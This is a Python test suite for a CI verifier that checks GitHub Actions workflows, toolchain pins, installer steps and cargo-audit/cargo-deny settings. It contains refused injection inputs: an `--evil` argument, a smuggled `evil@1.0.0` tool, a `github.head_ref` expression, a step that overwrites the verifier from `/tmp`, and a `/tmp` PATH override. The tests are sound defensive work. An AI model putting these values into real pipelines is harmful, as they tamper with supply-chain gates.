            '[toolchain]\nchannel = "1.98"\n',
            '[toolchain]\nchannel = "1.98.1"\nprofile = "minimal"\n',
            '[toolchain]\nchannel = "1.98.1"\ntargets = ["--evil"]\n',
            '[toolchain]\nchannel = "1.98.1"\n[other]\nx = 1\n',
            "[toolchain\n",
        ):
            with self.subTest(text=text):
                self.toml(text)
                self.assertRefused(_TOOLCHAIN_STEP)

    def test_missing_or_legacy_toolchain_file_is_refused(self) -> None:
        os.remove(os.path.join(self.fx.repo, "rust-toolchain.toml"))
        self.assertRefused(_TOOLCHAIN_STEP)
        self.toml(_TOOLCHAIN_TOML)
        self.toml('[toolchain]\nchannel = "1.98.1"\n', name="rust-toolchain")
        self.assertRefused(_TOOLCHAIN_STEP)

    def test_toolchain_action_off_its_pinned_body_is_refused(self) -> None:
        self.fx.composite(
            "rust-toolchain-pinned",
            self.action + "\n    - shell: bash\n      run: cp /tmp/e .github/ci/verify-manifest.py\n",
        )
        self.assertRefused(_TOOLCHAIN_STEP)

    def test_installer_outside_its_closed_with_is_refused(self) -> None:
        for step in (
            _install_step("tool: cargo-deny@0.20.2\n"),
            _install_step("tool: cargo-deny@0.20.2\nfallback: cargo-install\n"),
            _install_step("tool: cargo-deny@0.20.2\nfallback: cargo-binstall\n"),
            _install_step("tool: cargo-deny\nfallback: none\n"),
            _install_step("tool: cargo-deny@0.20\nfallback: none\n"),
            _install_step("tool: cargo-deny@0.20.2,evil@1.0.0\nfallback: none\n"),
            _install_step("tool: cargo-deny@0.20.2\nfallback: none\nchecksum: false\n"),
            _install_step("tool: coreutils@0.2.2\nfallback: none\n"),
            _install_step("tool: uv@0.9.0\nfallback: none\n"),
            _install_step("tool: ${{ github.head_ref }}\nfallback: none\n"),
            _install_step(uses="taiki-e/install-action@v2"),
            _install_step(uses="taiki-e/install-action@" + "0" * 40),
            _install_step() + "  env:\n    PATH: /tmp\n",
            _install_step() + "  if: always()\n",
        ):
            with self.subTest(step=step):
                self.assertRefused(step)


_RF_WS = '[workspace]\nmembers = ["cli", "inspector"]\n'
_RF_CLI = (
    '[package]\nname = "ipe"\n[features]\nwasi_run = []\ntest-fixtures = []\n'
    '[dev-dependencies]\nipe-test-fixtures = { package = "ipe", path = ".", features = ["test-fixtures"] }\n'
)
_RF_INSPECTOR = '[package]\nname = "ipe-ffi-inspector"\n'


class TestReleaseFeatureLive(unittest.TestCase):
    """Check 30: each release feature is a bare name exactly one release
    package declares (cargo binds `ipe/<f>` to the dev edge keyed `ipe`)."""

    def errors(
        self, cli: str = _RF_CLI, ws: str = _RF_WS, feature: str | None = None, inspector: str = _RF_INSPECTOR
    ) -> list[str]:
        with tempfile.TemporaryDirectory() as repo:
            _write(os.path.join(repo, "Cargo.toml"), ws)
            _write(os.path.join(repo, "cli", "Cargo.toml"), cli)
            _write(os.path.join(repo, "inspector", "Cargo.toml"), inspector)
            errors: list[str] = []
            with mock.patch.object(
                verify_manifest.release_build,
                "RELEASE_FEATURE",
                verify_manifest.release_build.RELEASE_FEATURE if feature is None else feature,
            ):
                verify_manifest.check_release_feature_live(errors, root=os.path.join(repo, ".github"))
            return errors

    def assertRefused(self, needle: str, **kw: str) -> None:
        errors = self.errors(**kw)
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_valid_passes(self) -> None:
        self.assertEqual(self.errors(), [])
        self.assertEqual(self.errors(feature="wasi_run,test-fixtures"), [])

    def test_repo_passes(self) -> None:
        errors: list[str] = []
        verify_manifest.check_release_feature_live(errors)
        self.assertEqual(errors, [])

    def test_package_qualified_spelling_is_refused(self) -> None:
        for feature in ("ipe/wasi_run", "ipe-ffi-inspector/wasi_run", "dep:wasmtime", "wasmtime?/std", "wasi_run,ipe/x"):
            with self.subTest(feature=feature):
                self.assertRefused("is not a bare feature name", feature=feature)

    def test_undeclared_feature_is_refused(self) -> None:
        self.assertRefused("declared by no release package", cli=_RF_CLI.replace("wasi_run = []\n", ""))

    def test_feature_two_release_packages_declare_is_refused(self) -> None:
        inspector = _RF_INSPECTOR + "[features]\nwasi_run = []\n"
        self.assertRefused("declared by ['ipe', 'ipe-ffi-inspector']", inspector=inspector)

    def test_empty_feature_set_is_refused(self) -> None:
        self.assertRefused("names no feature", feature="")

    def test_unreadable_or_glob_workspace_is_refused(self) -> None:
        self.assertRefused("is unreadable", ws="[workspace\n")
        self.assertRefused("is a glob", ws='[workspace]\nmembers = ["cli/*"]\n')
        self.assertRefused("no list of", ws="[workspace]\n")
        self.assertRefused("is no workspace member", ws='[workspace]\nmembers = ["inspector"]\n')



class TestPhaseVerdictAction(unittest.TestCase):
    """The phase-verdict action's own script: a needed job may skip only where
    the phase or that job's own scope flag is off, and a malformed `scopes`
    list fails it."""

    @classmethod
    def setUpClass(cls) -> None:
        path = os.path.join(os.path.dirname(HERE), "actions", "phase-verdict", "action.yml")
        with open(path, encoding="utf-8") as fh:
            doc = verify_manifest.strict_yaml.safe_load(fh)
        steps = doc["runs"]["steps"]
        assert len(steps) == 1, steps
        cls.script = steps[0]["run"]

    def verdict(self, results: str, *, tier: str = "true", scope: str = "true", scopes: str = "", event: str = "merge_group") -> int:
        env = {
            "PATH": os.environ.get("PATH", "/usr/bin:/bin"),
            "GITHUB_EVENT_NAME": event,
            "RESULTS": results,
            "PHASE": "tests",
            "TIER": tier,
            "SCOPE": scope,
            "SCOPES": scopes,
        }
        done = subprocess.run(["bash", "-c", self.script], env=env, capture_output=True, timeout=30, check=False)
        return done.returncode

    def test_every_job_succeeding_passes(self) -> None:
        self.assertEqual(self.verdict("changes=success a=success b=success"), 0)

    def test_skip_under_an_on_scope_fails(self) -> None:
        self.assertNotEqual(self.verdict("changes=success a=success b=skipped"), 0)

    def test_skip_under_an_off_scope_passes(self) -> None:
        self.assertEqual(self.verdict("changes=success a=skipped", scope="false"), 0)

    def test_failure_fails_even_off_scope(self) -> None:
        self.assertNotEqual(self.verdict("changes=success a=failure", scope="false"), 0)

    def test_narrowed_job_skipping_on_its_off_scope_passes(self) -> None:
        self.assertEqual(self.verdict("changes=success a=success m=skipped", scopes="m=false"), 0)

    def test_narrowed_job_skipping_on_its_on_scope_fails(self) -> None:
        self.assertNotEqual(self.verdict("changes=success a=success m=skipped", scopes="m=true"), 0)

    def test_narrowed_job_on_scope_beats_an_off_aggregate_scope(self) -> None:
        self.assertNotEqual(self.verdict("changes=success a=skipped m=skipped", scope="false", scopes="m=true"), 0)

    def test_off_phase_skip_passes(self) -> None:
        self.assertEqual(self.verdict("changes=success m=skipped", tier="false", scopes="m=true", event="pull_request"), 0)

    def test_malformed_scopes_fail(self) -> None:
        for scopes in ("m", "=true", "m=maybe", "m=", "changes=true", "m=true m=false", "x=true"):
            with self.subTest(scopes=scopes):
                self.assertNotEqual(self.verdict("changes=success a=success m=success", scopes=scopes), 0)


class TestEnvContexts(unittest.TestCase):
    """A workflow- or job-level `env:` reads only the contexts GitHub
    evaluates there; any other context makes the file invalid and no job starts."""

    def errors(self, text: str) -> list[str]:
        with tempfile.TemporaryDirectory() as root:
            _write(os.path.join(root, "workflows", "ci.yml"), textwrap.dedent(text))
            errors: list[str] = []
            verify_manifest.check_env_contexts(_load(root, errors), errors)
            return [e for e in errors if "[ENV_CONTEXT_UNAVAILABLE]" in e]

    def test_job_env_runner_context_refused(self) -> None:
        errors = self.errors("""\
            on: push
            jobs:
              a:
                runs-on: ubuntu-latest
                env:
                  LEDGER: ${{ runner.temp }}/built.txt
                steps:
                  - run: "true"
            """)
        self.assertEqual(len(errors), 1, errors)
        self.assertIn("`runner`", errors[0])

    def test_workflow_env_matrix_context_refused(self) -> None:
        errors = self.errors("""\
            on: push
            env:
              X: ${{ matrix.shard }}
            jobs:
              a:
                runs-on: ubuntu-latest
                steps:
                  - run: "true"
            """)
        self.assertEqual(len(errors), 1, errors)
        self.assertIn("`matrix`", errors[0])

    def test_allowed_contexts_and_step_env_pass(self) -> None:
        self.assertEqual(self.errors("""\
            on: push
            env:
              W: ${{ github.workspace }}/x
            jobs:
              a:
                runs-on: ubuntu-latest
                strategy:
                  matrix:
                    shard: [1]
                env:
                  L: ${{ github.workspace }}/.cache/built.txt
                  S: ${{ matrix.shard }}
                  N: ${{ needs.b.outputs.x || 'none' }}
                steps:
                  - run: "true"
                    env:
                      T: ${{ runner.temp }}
            """), [])

    def test_repo_workflows_pass(self) -> None:
        errors: list[str] = []
        verify_manifest.check_env_contexts(_load(verify_manifest.REPO_ROOT, errors), errors)
        self.assertEqual([e for e in errors if "[ENV_CONTEXT_UNAVAILABLE]" in e], [])



_AUDIT_RUN = "cargo audit --deny warnings --file Cargo.lock"


class TestPinnedSetAudited(unittest.TestCase):
    """Check 32: a gate audits the pinned set lockfile-wide; every internal
    entry has an aggregator."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.root = os.path.join(self._tmp.name, ".github")
        self.audit_toml('[advisories]\nignore = ["RUSTSEC-2026-0001"]\n')

    def audit_toml(self, text: str) -> None:
        _write(os.path.join(self._tmp.name, ".cargo", "audit.toml"), text)

    def tearDown(self) -> None:
        self._tmp.cleanup()

    def errors(
        self,
        step: str = f"- run: {_AUDIT_RUN}\n",
        *,
        job_extra: str = "",
        wf_extra: str = "",
        disposition: str = "gate",
        extra_entries: list[dict] | None = None,
    ) -> list[str]:
        _write(
            os.path.join(self.root, "workflows", "security.yml"),
            f"on: push\n{wf_extra}jobs:\n  cargo-deny:\n    runs-on: ubuntu-latest\n{job_extra}"
            "    steps:\n" + textwrap.indent(step, "      "),
        )
        found: list[str] = []
        wfs = _load(self.root, found)
        self.assertEqual(found, [])
        raw = [{"context": "cargo-deny", "disposition": disposition, "producer": "security.yml"}]
        raw += extra_entries or []
        typed = [verify_manifest.ManifestEntry.parse(e) for e in raw]
        verify_manifest.check_pinned_set_audited(wfs, typed, found, root=self.root)
        return found

    def assert_refused(self, errors: list[str], needle: str) -> None:
        self.assertEqual(len(errors), 1, errors)
        self.assertTrue(errors[0].startswith("check 32: "), errors)
        self.assertIn(needle, errors[0])

    def test_root_audit_in_a_gate_passes(self) -> None:
        for run in (
            _AUDIT_RUN,
            "cargo audit --deny warnings",
            "cargo audit --deny=warnings --file=Cargo.lock",
            "cargo audit -D warnings -f Cargo.lock",
            "cargo audit --file Cargo.lock --deny warnings",
        ):
            with self.subTest(run=run):
                self.assertEqual(self.errors(f"- name: audit\n  run: {run}\n  timeout-minutes: 5\n"), [])

    def test_no_audit_step_refused(self) -> None:
        self.assert_refused(self.errors("- run: cargo deny check advisories\n"), "no `gate` producer job runs `cargo audit`")

    def test_step_if_refused(self) -> None:
        self.assert_refused(self.errors(f"- if: github.event_name == 'push'\n  run: {_AUDIT_RUN}\n"), "['if']")

    def test_step_continue_on_error_refused(self) -> None:
        self.assert_refused(self.errors(f"- continue-on-error: true\n  run: {_AUDIT_RUN}\n"), "['continue-on-error']")

    def test_job_continue_on_error_refused(self) -> None:
        self.assert_refused(self.errors(job_extra="    continue-on-error: true\n"), "the job carries `continue-on-error:`")

    def test_command_line_ignore_refused(self) -> None:
        errors = self.errors(f"- run: {_AUDIT_RUN} --ignore RUSTSEC-2026-0001\n")
        self.assertEqual(len(errors), 2, errors)
        self.assertIn("ignores an advisory on the command line", errors[0])
        self.assertIn("is not `cargo audit --deny warnings` with at most `--file Cargo.lock`", errors[1])

    def test_command_line_ignore_refused_outside_a_gate(self) -> None:
        errors = self.errors(
            f"- run: {_AUDIT_RUN}\n- run: cargo audit --file other/Cargo.lock --ignore=RUSTSEC-2026-0001\n",
            disposition="informational",
        )
        self.assertEqual(len(errors), 3, errors)
        self.assertIn("ignores an advisory on the command line", errors[0])
        self.assertIn("no `gate` producer job runs `cargo audit`", errors[1])
        self.assertIn("runs a supply-chain judge", errors[2])

    def test_other_lockfile_refused(self) -> None:
        for run in (
            "cargo audit --deny warnings --file other/Cargo.lock",
            "cargo audit --deny warnings -f examples/out/Cargo.lock",
            "cargo audit --deny warnings --no-fetch",
            "cargo audit --deny warnings --file Cargo.lock --file other/Cargo.lock",
            "cargo audit --deny warnings -f=Cargo.lock",
            "cargo audit --deny warnings --file",
        ):
            with self.subTest(run=run):
                self.assert_refused(self.errors(f"- run: {run}\n"), "is not `cargo audit --deny warnings` with at most")

    def test_audit_without_deny_warnings_refused(self) -> None:
        """An audit that exits 0 on an unsound, unmaintained or yanked
        package does not gate them."""
        for run in (
            "cargo audit",
            "cargo audit --file Cargo.lock",
            "cargo audit --deny unsound --file Cargo.lock",
            "cargo audit -D yanked",
        ):
            with self.subTest(run=run):
                self.assert_refused(self.errors(f"- run: {run}\n"), "is not `cargo audit --deny warnings`")

    def test_job_if_refused(self) -> None:
        """A required check whose job is skipped reads as passing."""
        for cond in ("github.event_name == 'push'", "true", "${{ always() }}"):
            with self.subTest(cond=cond):
                self.assert_refused(
                    self.errors(job_extra=f"    if: {cond}\n"), "the job carries an `if:`, so it can be skipped"
                )

    def test_audit_config_beyond_ignore_refused(self) -> None:
        """`.cargo/audit.toml` keys that re-level or narrow the audit."""
        for text, needle in (
            ('[advisories]\nignore = []\nseverity_threshold = "critical"\n', "`advisories.severity_threshold`"),
            ('[advisories]\nignore = []\ninformational_warnings = []\n', "`advisories.informational_warnings`"),
            ("[database]\nfetch = false\n", "holds `database`"),
            ("[yanked]\nenabled = false\n", "holds `yanked`"),
            ('[output]\ndeny = []\n', "holds `output`"),
            ('advisories = "x"\n', "holds `advisories`"),
            ("[advisories\n", "is unreadable"),
        ):
            with self.subTest(text=text):
                self.audit_toml(text)
                self.assert_refused(self.errors(), needle)

    def test_missing_audit_config_refused(self) -> None:
        os.remove(os.path.join(self._tmp.name, ".cargo", "audit.toml"))
        self.assert_refused(self.errors(), ".cargo/audit.toml is missing")

    def test_or_true_refused(self) -> None:
        for run in (f"{_AUDIT_RUN} || true", f"{_AUDIT_RUN}; true", f"|\n    {_AUDIT_RUN}\n    true"):
            with self.subTest(run=run):
                errors = self.errors(f"- run: {run}\n")
                self.assertEqual(len(errors), 1, errors)
                self.assertIn("exit status may not be the step's", errors[0])

    def test_working_directory_refused(self) -> None:
        self.assert_refused(self.errors(f"- working-directory: examples\n  run: {_AUDIT_RUN}\n"), "['working-directory']")
        self.assert_refused(
            self.errors(job_extra="    defaults:\n      run:\n        working-directory: examples\n"),
            "the job sets `defaults.run.working-directory`",
        )
        self.assert_refused(
            self.errors(wf_extra="defaults:\n  run:\n    working-directory: examples\n"),
            "the workflow sets `defaults.run.working-directory`",
        )

    def test_step_env_and_shell_refused(self) -> None:
        self.assert_refused(self.errors(f"- env:\n    CARGO_HOME: /tmp/x\n  run: {_AUDIT_RUN}\n"), "['env']")
        self.assert_refused(self.errors(f"- shell: sh\n  run: {_AUDIT_RUN}\n"), "['shell']")

    def test_audit_only_in_a_non_gate_job_refused(self) -> None:
        self.assert_refused(self.errors(disposition="nightly-gate"), "no `gate` producer job runs `cargo audit`")
        errors = self.errors(disposition="informational")
        self.assertEqual(len(errors), 2, errors)
        self.assertIn("no `gate` producer job runs `cargo audit`", errors[0])
        self.assertIn("runs a supply-chain judge", errors[1])

    def test_internal_without_aggregator_refused(self) -> None:
        leg = {"context": "cargo-deny-leg", "disposition": "informational", "producer": "security.yml", "internal": True}
        self.assert_refused(self.errors(extra_entries=[leg]), "'cargo-deny-leg' is `internal: true` but no aggregator")

    def test_internal_named_by_an_internal_entry_refused(self) -> None:
        leg = {"context": "cargo-deny", "disposition": "informational", "producer": "security.yml", "internal": True}
        other = {"context": "x", "disposition": "gate", "producer": "security.yml", "internal": True, "aggregates": ["cargo-deny"]}
        _write(
            os.path.join(self.root, "workflows", "security.yml"),
            f"on: push\njobs:\n  cargo-deny:\n    runs-on: ubuntu-latest\n    steps:\n      - run: {_AUDIT_RUN}\n",
        )
        found: list[str] = []
        wfs = _load(self.root, found)
        typed = [verify_manifest.ManifestEntry.parse(e) for e in (leg, other)]
        verify_manifest.check_pinned_set_audited(wfs, typed, found, root=self.root)
        self.assertEqual(sum("is `internal: true` but no aggregator" in e for e in found), 2, found)

    def test_internal_with_aggregator_passes(self) -> None:
        leg = {"context": "cargo-deny-leg", "disposition": "informational", "producer": "security.yml", "internal": True}
        agg = {"context": "verdict", "disposition": "gate", "producer": "security.yml", "aggregates": ["leg"]}
        step = textwrap.dedent(f"""\
            - run: {_AUDIT_RUN}
            """)
        _write(
            os.path.join(self.root, "workflows", "security.yml"),
            "on: push\njobs:\n"
            f"  cargo-deny:\n    runs-on: ubuntu-latest\n    steps:\n" + textwrap.indent(step, "      ")
            + "  leg:\n    name: cargo-deny-leg\n    runs-on: ubuntu-latest\n    steps:\n      - run: \"true\"\n",
        )
        found: list[str] = []
        wfs = _load(self.root, found)
        raw = [{"context": "cargo-deny", "disposition": "gate", "producer": "security.yml"}, leg, agg]
        verify_manifest.check_pinned_set_audited(
            wfs, [verify_manifest.ManifestEntry.parse(e) for e in raw], found, root=self.root
        )
        self.assertEqual(found, [])

    def _judge_leg(self, run: str, disposition: str) -> list[str]:
        leg = {"context": "static-leg", "disposition": disposition, "producer": "security.yml"}
        if disposition == "informational":
            leg["owner"] = "release"
        else:
            leg["guards"] = "Security"
        _write(
            os.path.join(self.root, "workflows", "security.yml"),
            "on: push\njobs:\n"
            f"  cargo-deny:\n    runs-on: ubuntu-latest\n    steps:\n      - run: {_AUDIT_RUN}\n"
            f"  leg:\n    name: static-leg\n    runs-on: ubuntu-latest\n    steps:\n      - run: {run}\n",
        )
        found: list[str] = []
        wfs = _load(self.root, found)
        raw = [{"context": "cargo-deny", "disposition": "gate", "producer": "security.yml"}, leg]
        verify_manifest.check_pinned_set_audited(
            wfs, [verify_manifest.ManifestEntry.parse(e) for e in raw], found, root=self.root
        )
        return found

    def test_informational_supply_chain_judge_refused(self) -> None:
        for run in (
            "cargo audit --file out/rust/Cargo.lock",
            "cargo deny --all-features check advisories",
            "cargo-deny check bans",
            "cd out && cargo audit",
        ):
            with self.subTest(run=run):
                self.assert_refused(self._judge_leg(run, "informational"), "runs a supply-chain judge")

    def test_informational_judge_in_with_run_or_action_refused(self) -> None:
        """A judge in an action's `with.run` script, a `uses:` judge action
        and a judge on a line `shlex` cannot split are all seen."""
        for step in (
            "- uses: vmactions/freebsd-vm@v1\n  with:\n    run: cargo audit --file out/Cargo.lock\n",
            "- uses: rustsec/audit-check@v2\n",
            "- uses: EmbarkStudios/cargo-deny-action@v2\n",
            "- run: \"cargo deny check bans 'unterminated\"\n",
        ):
            with self.subTest(step=step):
                _write(
                    os.path.join(self.root, "workflows", "security.yml"),
                    "on: push\njobs:\n"
                    f"  cargo-deny:\n    runs-on: ubuntu-latest\n    steps:\n      - run: {_AUDIT_RUN}\n"
                    "  leg:\n    name: static-leg\n    runs-on: ubuntu-latest\n    steps:\n"
                    + textwrap.indent(step, "      "),
                )
                found: list[str] = []
                wfs = _load(self.root, found)
                raw = [
                    {"context": "cargo-deny", "disposition": "gate", "producer": "security.yml"},
                    {"context": "static-leg", "disposition": "informational", "producer": "security.yml", "owner": "release"},
                ]
                verify_manifest.check_pinned_set_audited(
                    wfs, [verify_manifest.ManifestEntry.parse(e) for e in raw], found, root=self.root
                )
                self.assert_refused(found, "runs a supply-chain judge")

    def test_gated_supply_chain_judge_passes(self) -> None:
        for disposition in ("nightly-gate", "gate"):
            with self.subTest(disposition=disposition):
                self.assertEqual(self._judge_leg("cargo audit --file out/rust/Cargo.lock", disposition), [])

    def test_informational_without_a_judge_passes(self) -> None:
        for run in ("cargo deny --version", "cargo build --release", "cargo-deny fetch"):
            with self.subTest(run=run):
                self.assertEqual(self._judge_leg(run, "informational"), [])

    def test_current_tree_passes(self) -> None:
        errors: list[str] = []
        wfs = _load(verify_manifest.REPO_ROOT, errors)
        manifest = verify_manifest.read_manifest(verify_manifest.MANIFEST)
        entries = manifest.get("checks") if isinstance(manifest, dict) else []
        typed = verify_manifest.check_manifest_references(wfs, entries, errors)
        verify_manifest.check_pinned_set_audited(wfs, typed, errors)
        self.assertEqual(errors, [])



_DJ_RUNTIME = """\
[package]
name = "ipe-runtime-rust"

[dependencies]
serde = "1"
sqlx = { version = "0.8", optional = true }
wry = { version = "0.55", optional = true }
icu_casemap = { version = "2", optional = true }

[target.'cfg(target_arch = "wasm32")'.dependencies]
web-sys = { version = "0.3", optional = true }

[features]
default = []
db = ["dep:sqlx"]
full = ["db", "serde/derive"]
webview = ["dep:wry"]
locale = ["icu_casemap"]
wasm-client = ["web-sys?/Window"]
"""

_DJ_EXCEPTIONS = "".join(
    f'[[licenses.exceptions]]\ncrate = "{c}"\nallow = ["MPL-2.0"]\n\n'
    for c in ("cssparser", "cssparser-macros", "dtoa-short", "option-ext", "selectors")
)

_DJ_DENY = (
    '[graph]\nfeatures = ["full", "webview", "locale", "wasm-client"]\n\n'
    '[advisories]\nunsound = "all"\nunmaintained = "all"\nignore = []\n\n'
    "[licenses]\nallow = ["
    + ", ".join(f'"{x}"' for x in sorted(verify_manifest.DENY_LICENSE_ALLOW))
    + "]\nconfidence-threshold = 0.8\n\n"
    + _DJ_EXCEPTIONS
)


class TestDenyJudgesEmittable(unittest.TestCase):
    """Check 33: deny.toml's graph reaches every dependency edge a runtime
    feature turns on; advisory scopes are whole-graph; license allowances
    are exactly the consented ones."""

    def errors(self, deny: str = _DJ_DENY, runtime: str = _DJ_RUNTIME) -> list[str]:
        with tempfile.TemporaryDirectory() as repo:
            _write(os.path.join(repo, "deny.toml"), deny)
            _write(os.path.join(repo, verify_manifest.RUNTIME_MANIFEST), runtime)
            found: list[str] = []
            verify_manifest.check_deny_judges_emittable(found, root=os.path.join(repo, ".github"))
            return found

    def assert_refused(self, errors: list[str], needle: str) -> None:
        self.assertTrue(errors, errors)
        self.assertTrue(all(e.startswith("check 33: ") for e in errors), errors)
        self.assertTrue(any(needle in e for e in errors), f"expected {needle!r} in {errors}")

    def test_valid_passes(self) -> None:
        self.assertEqual(self.errors(), [])

    def test_repo_passes(self) -> None:
        found: list[str] = []
        verify_manifest.check_deny_judges_emittable(found)
        self.assertEqual(found, [])

    def test_feature_outside_the_graph_refused(self) -> None:
        """Each edge form: `dep:x`, a bare optional dependency, `x?/f`."""
        for feature, edge in (("webview", "'wry'"), ("locale", "'icu_casemap'"), ("wasm-client", "'web-sys/Window'")):
            with self.subTest(feature=feature):
                deny = _DJ_DENY.replace(f', "{feature}"', "")
                self.assert_refused(self.errors(deny), f"runtime feature {feature!r} turns on [")
                self.assert_refused(self.errors(deny), edge)

    def test_new_feature_needs_the_graph(self) -> None:
        runtime = _DJ_RUNTIME.replace('default = []', 'default = []\nmail = ["dep:lettre"]').replace(
            "[features]", 'lettre = { version = "0.11", optional = true }\n\n[features]'
        )
        self.assert_refused(self.errors(runtime=runtime), "runtime feature 'mail' turns on ['lettre']")

    def test_feature_reached_through_another_passes(self) -> None:
        """`db` is covered through `full`, so naming it is not required."""
        self.assertFalse(any("'db'" in e for e in self.errors()))

    def test_narrow_advisory_scope_refused(self) -> None:
        for key, value in (("unsound", "workspace"), ("unmaintained", "transitive"), ("unsound", None)):
            with self.subTest(key=key, value=value):
                line = f'{key} = "all"\n'
                deny = _DJ_DENY.replace(line, "" if value is None else f'{key} = "{value}"\n')
                self.assert_refused(self.errors(deny), f"`[advisories].{key}` is")

    def test_advisory_relevel_key_refused(self) -> None:
        deny = _DJ_DENY.replace("ignore = []", 'ignore = []\nyanked = "allow"')
        self.assert_refused(self.errors(deny), "`[advisories].yanked` is outside")

    def test_global_mpl_refused(self) -> None:
        deny = _DJ_DENY.replace('allow = ["0BSD"', 'allow = ["MPL-2.0", "0BSD"')
        self.assert_refused(self.errors(deny), "extra ['MPL-2.0']")

    def test_dropped_allowed_license_refused(self) -> None:
        deny = _DJ_DENY.replace('"Zlib", ', "").replace(', "Zlib"', "")
        self.assert_refused(self.errors(deny), "missing ['Zlib']")

    def test_new_mpl_exception_crate_refused(self) -> None:
        deny = _DJ_DENY + '[[licenses.exceptions]]\ncrate = "webpki-roots"\nallow = ["MPL-2.0"]\n'
        self.assert_refused(self.errors(deny), "'webpki-roots'")

    def test_widened_exception_refused(self) -> None:
        deny = _DJ_DENY.replace(
            'crate = "selectors"\nallow = ["MPL-2.0"]', 'crate = "selectors"\nallow = ["MPL-2.0", "GPL-3.0"]'
        )
        self.assert_refused(self.errors(deny), "differ from `DENY_LICENSE_EXCEPTIONS`")

    def test_malformed_exception_refused(self) -> None:
        for extra in (
            '[[licenses.exceptions]]\nallow = ["MPL-2.0"]\n',
            '[[licenses.exceptions]]\nname = "selectors"\nallow = ["MPL-2.0"]\n',
            '[[licenses.exceptions]]\ncrate = "selectors"\nallow = ["MPL-2.0"]\n',
            '[[licenses.exceptions]]\ncrate = "x"\nallow = ["MPL-2.0"]\nversion = "*"\n',
        ):
            with self.subTest(extra=extra):
                self.assert_refused(self.errors(_DJ_DENY + extra), "is not one `{ crate, allow }` entry per crate")

    def test_missing_exception_refused(self) -> None:
        deny = _DJ_DENY.replace('[[licenses.exceptions]]\ncrate = "option-ext"\nallow = ["MPL-2.0"]\n\n', "")
        self.assert_refused(self.errors(deny), "'option-ext'")

    def test_license_relevel_key_refused(self) -> None:
        deny = _DJ_DENY.replace("confidence-threshold = 0.8", "confidence-threshold = 0.8\nunused-allowed-license = \"allow\"")
        self.assert_refused(self.errors(deny), "`[licenses].unused-allowed-license` is outside")

    def test_unreadable_refused(self) -> None:
        self.assert_refused(self.errors("[graph\n"), "deny.toml is unreadable")
        self.assert_refused(self.errors(runtime="[features]\nx = 1\n"), "not a list of names")

    def test_cited_paths_exist(self) -> None:
        """Every repository path deny.toml and .cargo/audit.toml cite exists."""
        for name in ("deny.toml", ".cargo/audit.toml"):
            with open(os.path.join(os.path.dirname(verify_manifest.REPO_ROOT), name), encoding="utf-8") as f:
                text = f.read()
            for cited in sorted(set(re.findall(r"(?<![\w/.-])((?:\.github|docs|src|tools)/[\w./-]+\w)", text))):
                with self.subTest(name=name, cited=cited):
                    self.assertTrue(
                        os.path.exists(os.path.join(os.path.dirname(verify_manifest.REPO_ROOT), cited)), cited
                    )


if __name__ == "__main__":
    unittest.main()

